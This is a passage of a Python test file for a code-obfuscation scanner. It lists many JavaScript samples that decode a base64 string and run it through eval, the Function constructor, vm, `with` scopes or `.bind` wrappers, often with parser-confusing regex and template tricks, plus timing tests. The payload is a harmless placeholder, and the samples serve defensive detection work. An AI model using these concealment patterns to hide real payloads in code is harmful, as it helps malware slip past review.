        "  with (scope) { setTimeout(cb, 0); } return box; }\n",
        # A name given `this` inside a function is no global object.
        "function f(cb, d) {\n  var g = this;\n  Object.assign(g, { cb: atob(d) });\n"
        "  setTimeout(cb, 0);\n}\n",
    ],
)
def test_review_round3_benign_twins_stay_silent(tmp_path, body):
    _silent(tmp_path, {"app.js": _PLACE + body}, DECODE_EXEC)


# --- Review round 4: the arguments of any `.bind` are read again (a plain-looking target may
# run them through eval); `with (name)` over a name holding an object literal; more names for
# the global object (a choice between global objects, `Function("return this")()`, a top-level
# `var g = this`); a template literal in a destructuring falls back to every name.
_REVIEW_ROUND4_ATTACKS = [
    ('k_bind_arrow_wrapper', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'const run = c => (0, eval)(c);\n'
     'setTimeout(run.bind(null, stage), 0);\n'),
    ('k_bind_computed_destructure', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     "const { ['ev' + 'al']: e } = globalThis;\n"
     'setTimeout(e.bind(null, stage), 0);\n'),
    ('k_bind_factory', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'function getRunner() { return globalThis.eval; }\n'
     'const runner = getRunner();\n'
     'setTimeout(runner.bind(null, stage), 0);\n'),
    ('k_bind_function_ctor_alias', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'const F = (function () {}).constructor;\n'
     'setTimeout(F.bind(null, stage)(), 0);\n'),
    ('k_bind_let_later', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'let e;\n'
     'e = (0, eval);\n'
     'setTimeout(e.bind(null, stage), 0);\n'),
    ('k_bind_member_assigned', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'const obj = {};\n'
     'obj.run = eval;\n'
     'setTimeout(obj.run.bind(null, stage), 0);\n'),
    ('k_bind_new_function_wrapper', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'function run(c) { return new Function(c)(); }\n'
     'setTimeout(run.bind(null, stage), 0);\n'),
    ('k_bind_this_field_eval', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'const o = { go() { setTimeout(this.run.bind(this, stage), 0); } };'
     '\n'
     'o.run = eval;\n'
     'o.go();\n'),
    ('k_bind_this_method', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'class R { run(c) { return eval(c); } go(s) { setTimeout(this.run.b'
     'ind(this, s), 0); } }\n'
     'new R().go(stage);\n'
     'setTimeout(new R().run.bind(null, stage), 0);\n'),
    ('k_bind_vm', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     "const vm = require('vm');\n"
     'setTimeout(vm.runInThisContext.bind(vm, stage), 0);\n'),
    ('k_bind_wrapper_fn', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'function run(c) { return eval(c); }\n'
     'setTimeout(run.bind(null, stage), 0);\n'),
    ('k_bind_wrapper_fn_helper', 's.js',
     "function unwrap(b) { return Buffer.from(b, 'base64').toString('utf"
     "8'); }\n"
     "const payload = process.env.STAGE || 'Y29uc29sZS5sb2coJ3BsYWNlaG9s"
     "ZGVyJyk=';\n"
     'function run(c) { return eval(c); }\n'
     'setTimeout(run.bind(null, unwrap(payload)), 0);\n'),
    ('l_destructure_template_comma', 's.js',
     "const [x, stage] = [`${`,`}`, atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZG"
     "VyJyk=')];\n"
     'setTimeout(stage, 0);\n'),
    ('l_division_after_keyword_prop', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'const o = { in: 4 };\n'
     'setTimeout(o.in / 2 / 2 ? stage : stage, 0);\n'),
    ('l_hashbang', 's.js',
     "#!/usr/bin/env node '\n"
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(stage, 0);\n'),
    ('l_html_comment', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     '<!-- ?\n'
     'setTimeout(stage, 0);\n'),
    ('l_jsx_apostrophe', 's.jsx',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     "const el = <p>Don't</p>;\n"
     'setTimeout(stage, 0);\n'
     "const x = 'a';\n"),
    ('l_jsx_q_text', 's.jsx',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(<b>?</b> && stage, 0);\n'),
    ('l_regex_after_brace_stmt', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     "{} /'/.test(stage);\n"
     'setTimeout(stage, 0);\n'
     "// '\n"),
    ('l_regex_after_in', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     "setTimeout(('a' in /x?/) || stage, 0);\n"),
    ('l_regex_after_paren_stmt', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     "if (stage) /'/.test(stage);\n"
     'setTimeout(stage, 0);\n'
     "// '\n"),
    ('l_regex_after_typeof', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(typeof /x?/ && stage, 0);\n'),
    ('l_regex_after_void', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout((void /x?/, stage), 0);\n'),
    ('l_regex_eq_start', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(stage + /=?/.source.slice(9), 0);\n'),
    ('l_regex_slash_class', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(stage + /[/?]/.source.slice(9), 0);\n'),
    ('l_template_backtick_in_string', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     "setTimeout(`${'`'}` + stage, 0);\n"),
    ('l_template_comment_backtick', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     "setTimeout(`${/* ` */ ''}` + stage, 0);\n"),
    ('l_template_nested', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     "setTimeout(`${`${'?'}`}` + stage, 0);\n"),
    ('l_template_q_in_expr', 's.js',
     'let stage;\n'
     "stage = atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk=');\n"
     'setTimeout(`${0 ? 1 : 2}` + stage, 0);\n'),
    ('o_assign_function_this', 's.js',
     "Object.assign(Function('return this')(), { stage: atob('Y29uc29sZS"
     "5sb2coJ3BsYWNlaG9sZGVyJyk=') });\n"
     'setTimeout(stage, 0);\n'),
    ('o_assign_this_sloppy', 's.js',
     'var g = this;\n'
     "Object.assign(g, { stage: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJy"
     "k=') });\n"
     'setTimeout(stage, 0);\n'),
    ('o_assign_umd_ternary_alias', 's.js',
     "const g = typeof globalThis === 'object' ? globalThis : window;\n"
     "Object.assign(g, { stage: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJy"
     "k=') });\n"
     'setTimeout(stage, 0);\n'),
    ('o_with_variable', 's.js',
     "const scope = { stage: atob('Y29uc29sZS5sb2coJ3BsYWNlaG9sZGVyJyk='"
     ') };\n'
     'with (scope) { setTimeout(stage, 0); }\n'),
    ('o_with_variable_helper', 's.js',
     "function unwrap(b) { return Buffer.from(b, 'base64').toString('utf"
     "8'); }\n"
     "const payload = process.env.STAGE || 'Y29uc29sZS5sb2coJ3BsYWNlaG9s"
     "ZGVyJyk=';\n"
     'const scope = { stage: unwrap(payload) };\n'
     'with (scope) { setTimeout(stage, 0); }\n'),
]


@pytest.mark.parametrize(
    "sample, name, text", _REVIEW_ROUND4_ATTACKS, ids=[case[0] for case in _REVIEW_ROUND4_ATTACKS]
)
def test_review_round4_attacks_fire(tmp_path, sample, name, text):
    _fires(tmp_path, {name: text}, DECODE_EXEC)


@pytest.mark.parametrize(
    "text",
    [
        # Many long parameter lists of one function, and many calls giving it an object literal.
        ("function f(" + "a," * 400 + "){}\n") * 300 + "f({e:atob(x)});" * 200
        + "setTimeout(e,0);",
        # A one-letter name assigned many times, bound many times into a timer.
        "var e=atob(x);" + "e=e+1;" * 40000 + "setTimeout(e.bind(null,e),0);" * 200,
        # Many names given the global object, many literals copied onto one.
        "var g=globalThis;\n" * 20000 + "Object.assign(g,{s:atob(x)});" * 200 + "setTimeout(s,0);",
        # Deeply nested object literals under one `with`.
        "with(" + "{a:" * 2000 + "atob(x)" + "}" * 2000 + "){setTimeout(a,0)}",
    ],
    ids=["destructuring-heads", "bind-one-letter", "global-aliases", "nested-with"],
)
def test_key_paths_scan_in_bounded_time(tmp_path, text):
    import time

    from skilltotal.file_index import FileIndex
    from skilltotal.scanners.obfuscation import ObfuscationScanner

    (tmp_path / "b.js").write_text(text, encoding="utf-8", newline="\n")
    index = FileIndex.build(tmp_path, keep_minified=["b.js"], keep_max_bytes=20_000_000)
    started = time.perf_counter()
    ObfuscationScanner().scan(index)
    assert time.perf_counter() - started < 5.0
